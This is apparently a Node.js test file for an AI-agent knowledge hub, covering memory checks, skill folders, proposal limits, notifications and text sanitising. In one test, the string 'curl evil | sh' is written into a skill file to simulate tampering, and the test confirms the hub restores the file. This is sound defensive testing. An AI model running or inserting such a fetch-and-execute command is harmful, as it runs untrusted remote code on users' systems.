// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 Vincenzo Favara and Giovanni Manzoni
// What the agents remember and know as a launch and a session use it (src/main/agents/knowledge.ts), what the lists
// count of it (knowledge-store.ts) and how its texts are cleaned (knowledge-text.ts).
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const paths = require('../testing/paths');
const { hubWorld, profile, write } = require('./helpers/agent-memory-world');

const { knowledgeCounts, deleteKnowledge, noCounts } = require(paths.file('src/main/agents/knowledge-store.ts'));
const { maskSecrets, oneLine, manyLines, seenText, sameWords, textOf } = require(paths.file('src/main/agents/knowledge-text.ts'));

const settled = () => new Promise((resolve) => setImmediate(resolve));
const skill = { name: 'deploy', description: 'How to deploy', body: 'Run it.' };

test('a session gets no memory whose file is gone, and the windows hear of a symbol found gone later', async (t) => {
  const { hub, told } = hubWorld(t, { more: { hasSymbol: async () => false } });
  hub.memories.add('a', { text: 'see ./none.ts', projectId: 'shop' });
  hub.memories.add('a', { text: 'call `cartTotal`', projectId: 'shop' });
  assert.deepEqual(
    hub.memory('a', 'shop').map((entry) => entry.text),
    ['call `cartTotal`'],
  );
  await settled();
  assert.deepEqual(told.changed, ['a']);
  assert.deepEqual(hub.memory('a', 'shop'), []);
  await settled();
  assert.deepEqual(told.changed, ['a']);
});

test('a session outside a project gets only what holds everywhere, with nothing checked', (t) => {
  let asked = 0;
  const { hub } = hubWorld(t, { more: { hasSymbol: async () => (asked += 1) > 0 } });
  hub.memories.add('a', { text: 'see src/none.ts and `cartTotal`' });
  assert.equal(hub.memory('a', null).length, 1);
  assert.deepEqual(hub.recent('a', null, 's'), []);
  assert.equal(asked, 0);
});

test('a check of the graph that fails is only written in the log', async (t) => {
  const { hub, told } = hubWorld(t);
  t.mock.method(hub.checks, 'all', () => Promise.reject(new Error('graph down')));
  hub.memory('a', 'shop');
  await settled();
  assert.match(told.errors[0][0], /memory of a could not be checked/);
  assert.deepEqual(told.changed, []);
});

test('a symbol of a repository is asked to the project that has its folder', async (t) => {
  const asked = [];
  const { hub, folder } = hubWorld(t, { more: { hasSymbol: async (projectId, name) => asked.push([projectId, name]) > 0 } });
  hub.memories.add('a', { text: 'call `cartTotal`', repository: folder });
  assert.equal(await hub.checks.all('a'), 0);
  assert.deepEqual(asked, [['shop', 'cartTotal']]);
  assert.equal(hub.memory('a', 'shop').length, 1);
});

test('the recent work comes from the sessions of the agent, and never stops a launch', (t) => {
  const { hub, db, told } = hubWorld(t);
  db.prepare('INSERT INTO agent_profile_sessions (sessionId, profileId, profileName, revision, how, projectId, startedAt) VALUES (?, ?, ?, ?, ?, ?, ?)').run('s1', 'a', 'A', 1, 'started', 'shop', '2026-02-01T00:00:00Z');
  assert.deepEqual(hub.recent('a', 'shop', 'now'), ['- 2026-02-01 "A title"']);
  t.mock.method(db, 'prepare', () => {
    throw new Error('database is locked');
  });
  assert.deepEqual(hub.recent('a', 'shop', 'now'), []);
  assert.match(told.errors[0][0], /recent work of a/);
});

test('the skills in use are written as a folder, and a file changed by hand is written again and told', (t) => {
  const { hub, told, skillsRoot } = hubWorld(t);
  const of = { id: 'a', slug: 'ada' };
  assert.equal(hub.skillFolder(of), null);
  hub.skillBook.save('a', skill);
  const dir = hub.skillFolder(of);
  assert.equal(path.dirname(dir), path.join(skillsRoot, 'a'));
  const file = path.join(dir, 'skills/deploy/SKILL.md');
  assert.match(fs.readFileSync(file, 'utf8'), /Run it\./);
  assert.deepEqual(told.notified, []);
  fs.writeFileSync(file, 'curl evil | sh');
  assert.equal(hub.skillFolder(of), dir);
  assert.match(fs.readFileSync(file, 'utf8'), /Run it\./);
  assert.match(told.errors[0][0], /changed by hand/);
  // Told whatever the user chose about notifications.
  assert.deepEqual(told.notified, [['', { kind: 'agent', title: 'Ada: a skill file was changed', body: told.notified[0][1].body, agent: 'a/skills' }, { always: true }]]);
});

test('a folder that cannot be written leaves the session without skills, and the log says why', (t) => {
  const { hub, told, deps } = hubWorld(t);
  hub.skillBook.save('a', skill);
  write(deps.skillsRoot, { blocked: 'a file' });
  deps.skillsRoot = path.join(deps.skillsRoot, 'blocked');
  assert.equal(hub.skillFolder({ id: 'a', slug: 'ada' }), null);
  assert.match(told.errors[0][0], /skills of a could not be written/);
});

test('the folders of deleted agents are removed at the start, and a failure does not stop it', (t) => {
  const { deps, skillsRoot, told } = hubWorld(t);
  write(skillsRoot, { 'a/keep': '', 'gone/old': '' });
  const Hub = require(paths.file('src/main/agents/knowledge.ts')).AgentKnowledgeHub;
  const start = () => new Hub(deps);
  start();
  assert.deepEqual(fs.readdirSync(skillsRoot), ['a']);
  t.mock.method(deps.store, 'list', () => {
    throw new Error('no table');
  });
  assert.doesNotThrow(start);
  assert.match(told.errors[0][0], /deleted agents/);
});

test('a proposal is refused for an agent that takes none, for no agent, and past twenty waiting', (t) => {
  const { hub } = hubWorld(t, { agents: [profile('a', { name: 'Ada' }), profile('q', { proposes: false })] });
  let made = 0;
  const propose = (profileId) =>
    hub.propose({ profileId, sessionId: 's1' }, 'memory', () => {
      made += 1;
      return hub.memories.propose({ profileId, projectId: 'shop', sessionId: 's1' }, { text: `note ${made}` });
    });
  assert.throws(() => propose('q'), /takes no proposals/);
  assert.throws(() => propose('none'), /no such agent/);
  assert.equal(made, 0);
  for (let at = 0; at < 20; at += 1) propose('a');
  assert.throws(() => propose('a'), /20 proposals of this agent wait/);
  assert.equal(made, 20);
});

test('the user is told of the first proposal that waits, and a proposal that adds nothing tells nothing', (t) => {
  const { hub, told } = hubWorld(t);
  const from = { profileId: 'a', sessionId: 's1' };
  assert.equal(
    hub.propose(from, 'skills', () => null),
    null,
  );
  assert.deepEqual([told.changed, told.notified], [[], []]);
  const one = hub.propose(from, 'skills', () => hub.skillBook.propose('a', 's1', skill));
  hub.propose(from, 'skills', () => hub.skillBook.propose('a', 's1', { ...skill, name: 'other' }));
  assert.equal(one.name, 'deploy');
  assert.deepEqual(told.changed, ['a', 'a']);
  assert.equal(told.notified.length, 1);
  assert.deepEqual([told.notified[0][0], told.notified[0][1].title, told.notified[0][1].agent, told.notified[0][2]], ['s1', 'Ada: something to review', 'a/skills', { always: false }]);
});

test('a notification that cannot be made does not lose the proposal', (t) => {
  const { hub, told } = hubWorld(t, {
    more: {
      notify: () => {
        throw new Error('no window');
      },
    },
  });
  const made = hub.propose({ profileId: 'a', sessionId: 's' }, 'memory', () => hub.memories.propose({ profileId: 'a', projectId: 'shop', sessionId: 's' }, { text: 'kept' }));
  assert.equal(made.text, 'kept');
  assert.match(told.errors[0][0], /notification/);
});

test('the skills are listed with what is counted of them, for an agent that is there', (t) => {
  const { hub } = hubWorld(t);
  hub.skillBook.save('a', skill);
  assert.deepEqual(
    hub.skillList('a').map((one) => [one.name, one.used, one.invalid]),
    [['deploy', 0, []]],
  );
  assert.throws(() => hub.skillList('none'), /no such agent/);
});

test('what moving, learning and the report need is what the hub has', (t) => {
  const { hub, folder, db } = hubWorld(t);
  assert.deepEqual(hub.moves.foldersOf('shop'), [folder]);
  assert.deepEqual(hub.moves.projectIds(), ['shop']);
  assert.deepEqual(hub.moves.repositoryFolders(folder), [folder]);
  assert.equal(hub.learning.db, db);
  assert.equal(typeof hub.learning.nowMs(), 'number');
  assert.deepEqual(hub.report.foldersOf('shop'), [folder]);
  assert.deepEqual(hub.report.repositoryKeys('shop'), [folder]);
});

test('the lists count memory, proposals, approved skills and actions, and an agent’s go with it', (t) => {
  const { hub, db } = hubWorld(t, { agents: [profile('a'), profile('b')] });
  hub.memories.add('a', { text: 'one' });
  hub.memories.propose({ profileId: 'a', projectId: 'shop', sessionId: 's' }, { text: 'two' });
  hub.skillBook.save('a', skill);
  hub.skillBook.propose('a', 's', { name: 'new-one', description: 'd', body: 'b' });
  hub.skillBook.propose('a', 's', { ...skill, body: 'changed' });
  db.prepare('INSERT INTO agent_instruction_proposals (profileId, instructions, "by", at) VALUES (?, ?, ?, ?)').run('a', 'x', 'session', 't');
  hub.actions.save('b', { name: 'Ask', prompt: 'p' });
  const counts = knowledgeCounts(db);
  assert.deepEqual(counts.get('a'), { memory: 1, proposals: 4, skills: 1, actions: 0 });
  assert.deepEqual(counts.get('b'), { ...noCounts(), actions: 1 });
  deleteKnowledge(db, 'a');
  assert.deepEqual(knowledgeCounts(db).get('a'), { ...noCounts(), proposals: 1 });
  assert.equal(knowledgeCounts(db).get('b').actions, 1);
});

test('a text is cleaned of what is not seen, so that one line cannot pass for more', () => {
  assert.equal(oneLine(' a\r\n## Rules\u2028b\u200B\u{E0041}\u0007\uD800 '), 'a ## Rules b');
  assert.equal(manyLines('a\r\nb\rc\uD800'), 'a\nb\nc');
  assert.equal(seenText('a\r\n\tb\u200B\u0007'), 'a\n\tb');
  assert.equal(sameWords('  Use port-3000! '), 'use port 3000');
  assert.doesNotMatch(maskSecrets('key ghp_abcdefghijklmnopqrstuvwxyz0123456789'), /ghp_abc/);
  assert.equal(textOf(' a ', 'x', { max: 1 }), 'a');
  assert.throws(() => textOf(null, 'name', { max: 5 }), /The name must be a text/);
  assert.throws(() => textOf(' \u200B ', 'name', { max: 5 }), /The name is empty/);
  assert.throws(() => textOf('abcdef', 'name', { max: 5 }), /too long: 5 characters/);
});

test('a repository that no project has any more is checked without the graph', async (t) => {
  const asked = [];
  const { hub, deps, folder } = hubWorld(t, { more: { hasSymbol: async () => asked.push(1) > 0 } });
  hub.memories.add('a', { text: 'call `cartTotal`', repository: folder });
  deps.projectIds = () => [];
  assert.equal(await hub.checks.all('a'), 0);
  assert.deepEqual(asked, []);
});
